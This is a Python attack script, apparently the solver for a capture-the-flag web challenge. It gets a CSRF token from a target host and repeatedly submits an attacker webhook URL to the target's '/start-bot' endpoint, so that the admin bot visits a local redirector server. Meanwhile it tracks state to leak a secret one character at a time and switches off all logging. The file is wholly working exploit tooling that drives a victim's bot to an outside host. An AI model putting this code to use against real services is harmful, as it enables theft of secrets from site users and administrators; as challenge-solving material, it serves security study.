from collections import defaultdict
from urllib.parse import quote
import httpx
import asyncio
from redirector.state import state
from redirector.serv import app
import logging
import os

# Disable Quart internal logs
logging.getLogger("quart.serving").setLevel(logging.CRITICAL)
logging.getLogger("hypercorn.error").setLevel(logging.CRITICAL)
logging.getLogger("asyncio").setLevel(logging.CRITICAL)

# Also silence logging globally
logging.disable(logging.CRITICAL)

# Disable access logs for Hypercorn if used under the hood
os.environ["QUART_RUN_ACCESS_LOG_FORMAT"] = ""
os.environ["QUART_RUN_LOG_LEVEL"] = "critical"


URL = "http://research.r3plican.dev:1337"
state["webhook"] = "http://test.n2l.team:80"

posemojis = [
      "^_^",
      ">_<",
      "owo",
      ":3",
      "uwu",
      "xD",
      "._.",
      "o_o",
      "T_T",
      "ಠ_ಠ",
      ":D",
      ":)",
      ":P",
      ";)",
      "-_-",
      ">:3",
      "♡",
      "｡^‿^｡",
      "(≧◡≦)",
      "ʕ•ᴥ•ʔ",
    ]

class BaseAPI:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url, timeout=30)

    async def index(self):
        r = await self.c.get("/")
        await self.get_csrf_token()
        
    async def get_csrf_token(self):
        try:
            r = await self.c.get("/csrf-token")
            self.csrf_token = r.json()["csrfToken"]
        except Exception as e:
            raise Exception("Failed to get CSRF token") from e
    async def submit(self, url) -> str:
        try:
            r= await self.c.post('/start-bot', json={
                "url": url,
                "timeout": 2500
            }, headers={
                "CSRF-Token": self.csrf_token
            })
            print(r.text)
            rjson = r.json()
            return rjson["message"] 
        except Exception as e:
            raise Exception("Failed to submit URL") from e
    
class API(BaseAPI):
     async def chaining(self, url) -> str:
        retries = 5
        for attempt in range(retries):
            try:
                await self.index()
                return await self.submit(url)
            except Exception as e:
                char_now = state["char_try_now"]
                if state["process"][char_now] > 0:
                    state["process"][char_now] -= 1
                    print(f"❌ {state['pos']} Decrease {char_now}")

                print(f"[!] Retry {attempt + 1}/{retries} failed: {e}")
                await asyncio.sleep(1)  # optional backoff
        return "Failed after retries timeout"
            
        
async def run_bot():
    api = API()
    # asyncio.sleep(5)  # Wait for the server to be ready
    for emoji in posemojis:
        state["pos"] = quote(emoji) 
        while True:
            if state["founded"].get(state["pos"]):
                state["all_char_arr"] = list(state["all_char"])
                state["list_char"].clear()
                state["process"] = defaultdict(int)
                break
            
            res = await api.chaining(state["webhook"])
            print('response:', res)

            if "has been closed" in res.lower() or "timeout" in res.lower():
                char_now = state["char_try_now"]
                if state["process"][char_now] > 0:
                    state["process"][char_now] -= 1
                    print(f"❌ {state['pos']} Decrease {char_now}")

async def run_server():
    await app.run_task(host="0.0.0.0", port=8080)

async def main():
    tasks = [
        asyncio.create_task(run_server()),
        asyncio.create_task(run_bot()),
    ]

    try:
        await asyncio.gather(*tasks)
    except asyncio.CancelledError:
        print("🔴 Tasks cancelled")
    except KeyboardInterrupt:
        print("🛑 Ctrl+C received, cancelling tasks...")
        for task in tasks:
            task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
    finally:
        print("✅ Clean shutdown complete")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("🧼 Fully stopped.")